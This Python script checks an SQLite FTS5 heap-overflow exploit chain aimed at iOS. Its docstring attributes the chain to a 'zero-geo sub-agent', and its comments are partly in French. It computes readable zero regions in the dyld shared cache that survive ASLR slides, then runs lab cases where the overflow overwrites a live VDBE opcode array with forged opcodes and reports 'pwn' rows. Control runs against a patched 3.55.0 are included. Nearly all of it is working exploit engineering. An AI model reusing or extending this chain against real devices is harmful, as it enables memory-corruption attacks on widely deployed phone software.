#!/usr/bin/env python3
"""check.py - full replay of the zero-geo sub-agent (wave 34, 2027-01-02).

Subject: find a readable zero region whose runtime address (static dsc
vmaddr + slide) fits the Issue 4 Mem.db encoding with nCol <= 168, the only
nCol range where the lab shows the FTS5 overflow hitting the live pIdxSelect
aOp (out = aOp - 1024).  Result: the encodable set at nCol <= 168 is exactly
7480 addresses in windows 0x{B}81_{b2}_{0..0x14xx}; reachable static ranges
are only [0x180000000, 0x181130000] and [0x251000000, 0x281120000]; a sample
of 158 images from the 27.3 dsc gives 2021 / 49153 slides (0x4000-aligned,
0..0x30000000) with a zero candidate; the candidate libobjc.A.dylib __TEXT
static 0x180448000 + slide 0xbb8000 = 0x181000000 executes the forged VDBE
program in the lab at nCol 160..168 (NBOP Integer 73 / ResultRow 86,
VACUUM rc=0, pwn 3 rows).  nCol 131..159 (out after the aOp or another live
block) and the nCol=439 candidate 0x275268100 (out after the aOp) miss.

Exit 0 if all checks pass.  Usage: python3 tools/check.py
"""
import glob
import os
import re
import shutil
import subprocess
import sys

HERE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
TOOLS = os.path.join(HERE, "tools")
DATA = os.path.join(HERE, "data")
LOGS = os.path.join(HERE, "logs")
W = os.environ.get("WORK", "/tmp/zero-geo")
RUN = os.path.join(W, "run")
SIM = os.path.join(W, "sim_enc")
CLI = os.path.join(W, "sq353")
CLI5 = os.path.join(W, "sq355")
PROBE = os.path.join(W, "varint_probe")
DSC = os.path.join(W, "dsc")
DYL = os.environ.get("NB_DYLIB", "/tmp/nb/ios/libsqlite3.dylib")
sys.path.insert(0, TOOLS)
import model  # noqa: E402
import gen  # noqa: E402
import goodset  # noqa: E402

os.makedirs(LOGS, exist_ok=True)
os.makedirs(RUN, exist_ok=True)
fails = 0


def ok(cond, msg):
    global fails
    print(("ok   " + msg) if cond else ("FAIL " + msg))
    if not cond:
        fails += 1


def skip(msg):
    print("skip " + msg)


def filtered(text):
    return "\n".join(ln for ln in text.splitlines()
                     if not ln.startswith("[T4] cb ")) + "\n"


def load_good168(path=None):
    path = path or os.path.join(DATA, "good168.txt")
    out = {}
    with open(path) as f:
        for ln in f:
            p = ln.split()
            if len(p) != 5:
                continue
            B, b0, b1, b2, mn = (int(x) for x in p)
            g = (B << 32) | 0x81000000 | (b2 << 16) | (b1 << 8) | b0
            out[g] = (B, b0, b1, b2, mn)
    return out


def pwn_rows(outdb):
    script = ".dbconfig defensive off\n.dbconfig writable_schema on\nSELECT count(*) FROM pwn;\n"
    r = subprocess.run([CLI, outdb], input=script, text=True,
                       capture_output=True, timeout=30)
    lines = [ln for ln in (r.stdout or "").splitlines() if re.fullmatch(r"\d+", ln)]
    return int(lines[-1]) if lines else -1


def check_varint():
    if not os.path.exists(PROBE):
        skip("varint_probe absent")
        return
    r = subprocess.run([PROBE], text=True, capture_output=True, timeout=30)
    out = (r.stdout or "") + (r.stderr or "")
    open(os.path.join(LOGS, "varint_probe.txt"), "w").write(out)
    ok(r.returncode == 0 and "GETVARINT32 e4 01 -> n=2 v=12801" in out,
       "varint_probe 3.53.0 : getvarint32(E4 01) = 12801")


def check_good168():
    good = load_good168()
    counts = {}
    for g, (B, b0, b1, b2, mn) in good.items():
        counts[B] = counts.get(B, 0) + 1
    ok(len(good) == 7480 and counts == {1: 1953, 2: 1703, 3: 1475, 4: 1268, 5: 1081},
       "good168.txt : 7480 adresses (par bloc B 1..5 : 1953/1703/1475/1268/1081)")
    bad = 0
    for g, (B, b0, b1, b2, mn) in good.items():
        ts = model.tail_stats(g)
        if not ts["ok"] or ts["dmax"] > 169 or ts["min_ncol"] != mn or mn > 168:
            bad += 1
            continue
        lo = max(0, -ts["mn"])
        hi = 168 - 1 - ts["mx"]
        if not any((1 - v0) not in ts["visited_offsets"] for v0 in range(lo, hi + 1)):
            bad += 1
    ok(bad == 0, "les 7480 adresses : tail_stats ok, delta<=169, min_ncol<=168, v0 sans 1")
    # exact recomputation
    res = goodset.analyse(ncol=168, B_list=(1, 2, 3, 4, 5))
    rec = set()
    for B in res:
        for b0, b1, b2, mn in res[B]:
            rec.add((B << 32) | 0x81000000 | (b2 << 16) | (b1 << 8) | b0)
    ok(rec == set(good.keys()),
       "recalcul goodset.analyse(168) == data/good168.txt (7480 adresses)")
    # spot values
    t0 = model.tail_stats(0x181000000)
    t15 = model.tail_stats(0x181000015)
    t16 = model.tail_stats(0x181000016)
    tc = model.tail_stats(0x275268100)
    ok(t0["ok"] and t0["min_ncol"] == 131 and t0["dmax"] == 129 and 0x181000000 in good,
       "0x181000000 : min_ncol 131, dmax 129, dans le bon ensemble")
    ok(t15["ok"] and t15["min_ncol"] == 167 and 0x181000015 in good
       and t16["ok"] and t16["min_ncol"] == 169 and 0x181000016 not in good,
       "0x181000015 (min_ncol 167, bon) / 0x181000016 (min_ncol 169, hors ensemble)")
    ok(tc["ok"] and tc["min_ncol"] == 439 and tc["dmax"] == 166 and 0x275268100 not in good,
       "0x275268100 (candidat vague 33) : min_ncol 439, hors ensemble nCol<=168")
    t281 = model.tail_stats(0x281000000)
    ok(t281["ok"] and t281["min_ncol"] == 133 and 0x281000000 in good,
       "0x281000000 : min_ncol 133, dans le bon ensemble")
    # designs
    d131 = model.design(fake_db=0x181000000, ncol=131)
    d168 = model.design(fake_db=0x181000000, ncol=168)
    ok(d131["S"] == d168["S"] and d168["a"] == 4 and d168["v0"] == 97
       and max(d168["C"]) == 130 and len(d168["input"]) == 809,
       "trame 0x181000000 identique a nCol=131 et 168 (a=4 v0=97 maxC=130, poslist 809 o)")
    d281 = model.design(fake_db=0x281000000, ncol=160)
    ok(max(d281["C"]) == 132 and len(d281["input"]) == 809,
       "trame 0x281000000 construite a nCol=160 (maxC=132, poslist 809 o)")
    d439 = model.design(fake_db=0x275268100, ncol=439)
    ok(max(d439["C"]) == 438 and len(d439["C"]) == 168 and len(d439["input"]) == 809,
       "trame 0x275268100 construite a nCol=439 (C=168, maxC=438)")
    low = None
    try:
        model.design(fake_db=0x275268100, ncol=438)
    except ValueError:
        low = True
    ok(low is True, "trame 0x275268100 impossible a nCol=438")


def check_bands():
    good = load_good168()
    Smax = 0x30000000
    st_min, st_max = 0x180000000, 0x2f4095000  # dsc static vmaddrs (seen: 0x1804.. .. 0x2f4095..)
    bands = []
    for B in (1, 2, 3, 4, 5):
        offs = [g - ((B << 32) | 0x81000000) for g in good if (g >> 32) == B]
        base = (B << 32) | 0x81000000
        lo = base - Smax
        hi = base + max(offs)
        ilo, ihi = max(lo, st_min), min(hi, st_max)
        if ilo <= ihi:
            bands.append((B, ilo, ihi))
    ok(bands == [(1, 0x180000000, 0x181130001), (2, 0x251000000, 0x281120001)],
       "bandes statiques atteignables (slide <= 0x30000000) : [0x180000000,0x181130001] "
       "et [0x251000000,0x281120001] seulement")
    ok(0x180448000 in range(0x180000000, 0x181130002)
       and 0x26cd04000 in range(0x251000000, 0x281120002)
       and 0x181733d3e not in range(0x180000000, 0x181130002)
       and 0x1e4154c08 not in range(0x180000000, 0x181130002),
       "exemples : libobjc 0x180448000 et kernel 0x26cd04000 atteignables ; "
       "Foundation 0x181733d3e et A0 0x1e4154c08 non (hors bandes)")


def check_frozen_scan():
    good = load_good168()
    path = os.path.join(DATA, "slide_candidates_168.txt")
    lines = open(path).read().splitlines()
    slides = set()
    bad = 0
    ex = {}
    for ln in lines:
        p = ln.split("\t")
        if len(p) != 8:
            bad += 1
            continue
        s = int(p[0], 16)
        lib, seg = p[1], p[2]
        static = int(p[3], 16)
        runtime = int(p[4], 16)
        r0 = int(p[5], 16)
        r1 = int(p[6], 16)
        mn = int(p[7])
        if (s % 0x4000) or s > 0x30000000 or runtime not in good:
            bad += 1
            continue
        if static != runtime - s or not (r0 <= static and static + 0x340 <= r1):
            bad += 1
            continue
        slides.add(s)
        ex[(s, lib)] = (seg, static, runtime, mn)
    ok(bad == 0 and len(lines) == 2021 and len(slides) == 2021 and len(lines) == len(slides),
       "data/slide_candidates_168.txt : 2021 slides couverts (1 candidat/slide), "
       "arithmetique static+slide=runtime ok, runtime dans le bon ensemble")
    ok(ex.get((0xbb8000, "libobjc.A.dylib")) == ("__TEXT", 0x180448000, 0x181000000, 131),
       "exemple slide 0xbb8000 : libobjc.A.dylib __TEXT static 0x180448000 -> 0x181000000 (min_ncol 131)")
    ok(ex.get((0x142fc000, "libsystem_darwin.dylib")) == ("__AUTH_CONST", 0x26cd04000, 0x281000000, 133),
       "exemple slide 0x142fc000 : libsystem_darwin __AUTH_CONST static 0x26cd04000 -> 0x281000000 "
       "(min_ncol 133 ; meme plage zero dans libsystem_kernel)")
    # conditional rescan of the two libs with lief
    libj = os.path.join(DSC, "libobjc.A.dylib")
    libk = os.path.join(DSC, "libsystem_kernel.dylib")
    if os.path.exists(libj) and os.path.exists(libk):
        try:
            import lief  # noqa: F401
            import slide_scan as ss
            runs_j = list(ss.zero_runs(libj))
            runs_k = list(ss.zero_runs(libk))
            goodj = ss.load_good(ss.GOOD)
            gsj = [g[0] for g in goodj]
            ok(any(r0 <= 0x180448000 and 0x180448000 + 0x340 <= r1
                   for (seg, r0, r1, kind, a, b) in runs_j),
               "libobjc.A.dylib : 0x180448000 dans une plage zero >= 0x340 (relu)")
            ok(any(r0 <= 0x26cd04000 and r1 - 0x26cd04000 >= 0x340
                   for (seg, r0, r1, kind, a, b) in runs_k),
               "libsystem_kernel.dylib : 0x26cd04000 dans une plage zero >= 0x340 (relu)")
            # rescan the two libs and compare slide counts to the frozen scan
            r = subprocess.run([sys.executable, os.path.join(TOOLS, "slide_scan.py"),
                                libj, libk], text=True, capture_output=True, timeout=120)
            out = (r.stdout or "") + (r.stderr or "")
            m1 = re.search(r"libobjc\.A\.dylib\s+runs=(\d+)\s+slides=(\d+)", out)
            m2 = re.search(r"libsystem_kernel\.dylib\s+runs=(\d+)\s+slides=(\d+)", out)
            ok(m1 is not None and m2 is not None and m1.group(2) == "40" and m2.group(2) == "56",
               "rescan libobjc (40 slides) et libsystem_kernel (56 slides) : identique au gel")
        except Exception as e:  # noqa: BLE001
            skip("rescan dsc (%s)" % e)
    else:
        skip("dsc locale absente (%s) : verification des plages zero non rejouee" % DSC)


def run_case(tag, db_addr, ncol, twice=True):
    db = os.path.join(RUN, "c%s.db" % tag)
    resc = gen.build(db, CLI, db_addr=db_addr, ncol=ncol, twice=twice, verbose=False)
    env = dict(os.environ, NB_DBG="1", NB_REPORT="1", NB_FAKE_ADDR=hex(db_addr))
    odb = os.path.join(RUN, "o%s.db" % tag)
    if os.path.exists(odb):
        os.remove(odb)
    r = subprocess.run([SIM, "run", db + "_vac.db", odb], text=True,
                       capture_output=True, env=env, timeout=120)
    out = filtered((r.stdout or "") + (r.stderr or ""))
    return resc, out, r.returncode, odb


def check_lab():
    # 1. nCol=168, 0x181000000 (libobjc __TEXT 0x180448000 + slide 0xbb8000)
    resc, out, rc, odb = run_case("168", 0x181000000, 168)
    d = resc["design"]
    open(os.path.join(LOGS, "sim_cand168.txt"), "w").write(out)
    ok("NBI4 fake_db=0x181000000 fake_area=mmap-ro" in out,
       "nCol=168 : page zero PROT_READ mappee a 0x181000000 (mmap-ro)")
    m = re.search(r"XZOVERFLOW rowid=1 out\.p=(0x[0-9a-f]+) .*?block=1024 .*?beyond_block=1024 "
                  r"src_head=([0-9a-f]+)", out)
    dhex = d["S"][1024:1056].hex()
    ok(m is not None and m.group(2) == dhex and out.count("XZOVERFLOW rowid=1") == 1,
       "nCol=168 : un XZOVERFLOW 1024 o, src_head = S[1024:1056] (slot 0 forge)")
    mx = re.search(r"XZREPORT next seq=\d+ alive=1 ptr=(0x[0-9a-f]+) req=1000 block=1024 "
                   r".*?head=([0-9a-f]+)", out)
    ok(m is not None and mx is not None and int(mx.group(1), 16) == int(m.group(1), 16) + 1024
       and mx.group(2) == dhex,
       "nCol=168 : voisin vivant = out.p+1024 (aOp du pIdxSelect), tete = S[1024:1056]")
    nbo = re.findall(r"NBOP n=\d+ aOp=(0x[0-9a-f]+) slot=(\d+) op=(\d+) p4t=(-?\d+) "
                     r"p5=(\d+) p1=(-?\d+) p2=(-?\d+) p3=(-?\d+)", out)
    ok(len(nbo) >= 2 and nbo[0][1] == "0" and nbo[0][2] == "73" and int(nbo[0][5]) == 2
       and int(nbo[0][6]) == 1 and nbo[0][3] == "0",
       "nCol=168 : NBOP slot 0 = OP_Integer(73) p1=2 p2=1 p4type=0")
    ok(len(nbo) >= 2 and nbo[1][1] == "1" and nbo[1][2] == "86" and int(nbo[1][5]) == 1
       and int(nbo[1][6]) == 1 and nbo[1][3] == "0",
       "nCol=168 : NBOP slot 1 = OP_ResultRow(86) p1=1 p2=1 p4type=0")
    ok("NBEXP " not in out and "SIMSEGV" not in out,
       "nCol=168 : NBEXP=0 (aucun reprepare), aucun SIGSEGV")
    ok("VACUUM main INTO " in out and ": rc=0 extended=0" in out,
       "nCol=168 : VACUUM main INTO rc=0")
    ok(re.search(r"NBCLEAR .*aVar0db=0x181000000.*nOp=18 nOpAlloc=25 nVar=2 nMem=7", out) is not None,
       "nCol=168 : finalisation pIdxSelect avec aVar[0].db=0x181000000")
    ok(pwn_rows(odb) == 3, "nCol=168 : pwn = 3 lignes dans la base compactee")

    # 2. nCol=131 same address: out is after the aOp, no forged opcode
    resc, out, rc, odb = run_case("131", 0x181000000, 131)
    open(os.path.join(LOGS, "sim_cand131.txt"), "w").write(out)
    m = re.search(r"XZOVERFLOW rowid=1 out\.p=(0x[0-9a-f]+)", out)
    mx = re.search(r"XZREPORT next=(0x[0-9a-f]+) .*?state=fresh", out)
    mao = re.search(r"NBSEEK pre .*?aOp=(0x[0-9a-f]+)", out)
    ok(m is not None and mx is not None and mao is not None
       and int(mao.group(1), 16) == int(m.group(1), 16) - 1024
       and int(mx.group(1), 16) == int(m.group(1), 16) + 1024
       and "NBOP n=" not in out and "NBEXP " not in out
       and rc == 0 and ": rc=0 extended=0" in out and pwn_rows(odb) == 3,
       "controle nCol=131 meme adresse : out = aOp+1024, voisin neuf, aucun NBOP, VACUUM rc=0, pwn=3")

    # 3. nCol=158: next block alive but no forged opcode (another live aOp)
    resc, out, rc, odb = run_case("158", 0x181000000, 158)
    m = re.search(r"XZOVERFLOW rowid=1 out\.p=(0x[0-9a-f]+)", out)
    mx = re.search(r"XZREPORT next seq=\d+ alive=1 ptr=(0x[0-9a-f]+) req=1000 block=1024", out)
    ok(m is not None and mx is not None and "NBOP n=" not in out and ": rc=0 extended=0" in out,
       "controle nCol=158 : voisin vivant mais aucun NBOP (autre aOp vivant)")

    # 4. nCol=160, 0x281000000 (libsystem_kernel __AUTH_CONST 0x26cd04000 + slide 0x142fc000)
    resc, out, rc, odb = run_case("281", 0x281000000, 160)
    open(os.path.join(LOGS, "sim_281_160.txt"), "w").write(out)
    d = resc["design"]
    nbo = re.findall(r"NBOP n=\d+ aOp=(0x[0-9a-f]+) slot=(\d+) op=(\d+)", out)
    ok(len(nbo) >= 2 and nbo[0][1] == "0" and nbo[0][2] == "73" and nbo[1][1] == "1"
       and nbo[1][2] == "86",
       "candidat B=2 nCol=160 (0x281000000) : NBOP Integer(73) puis ResultRow(86)")
    ok(": rc=0 extended=0" in out and "SIMSEGV" not in out and "NBEXP " not in out
       and re.search(r"NBCLEAR .*aVar0db=0x281000000.*nOp=18 nOpAlloc=25 nVar=2 nMem=7", out) is not None,
       "nCol=160 0x281000000 : VACUUM rc=0, finalisation aVar[0].db=0x281000000")
    ok(pwn_rows(odb) == 3, "nCol=160 0x281000000 : pwn = 3 lignes")
    r5 = subprocess.run([CLI5, os.path.join(RUN, "c281.db_vac.db"),
                         "VACUUM main INTO '%s';" % os.path.join(RUN, "o281_355.db")],
                        text=True, capture_output=True, timeout=60)
    t5 = (r5.stdout or "") + (r5.stderr or "")
    ok("corruption in table" in t5 and r5.returncode != 0,
       "controle 3.55.0 : VACUUM rejete (corruption in table)")

    # 5. nCol=439, 0x275268100: builds, overflows, but out is after the aOp
    resc, out, rc, odb = run_case("439", 0x275268100, 439)
    open(os.path.join(LOGS, "sim_pos439.txt"), "w").write(out)
    m = re.search(r"XZOVERFLOW rowid=1 out\.p=(0x[0-9a-f]+)", out)
    mx = re.search(r"XZREPORT next=(0x[0-9a-f]+) .*?state=fresh", out)
    mao = re.search(r"NBSEEK pre .*?aOp=(0x[0-9a-f]+)", out)
    ok(m is not None and out.count("XZOVERFLOW rowid=1") == 1 and mx is not None
       and mao is not None and int(mao.group(1), 16) == int(m.group(1), 16) - 1024
       and int(mx.group(1), 16) == int(m.group(1), 16) + 1024
       and "NBOP n=" not in out and ": rc=0 extended=0" in out and pwn_rows(odb) == 3,
       "nCol=439 0x275268100 : un XZOVERFLOW, out = aOp+1024, voisin neuf, aucun NBOP, "
       "VACUUM rc=0, pwn=3")


def main():
    check_varint()
    check_good168()
    check_bands()
    check_frozen_scan()
    check_lab()
    print()
    if fails:
        print("== %d FAIL" % fails)
        return 1
    print("== ALL OK")
    return 0


if __name__ == "__main__":
    sys.exit(main())
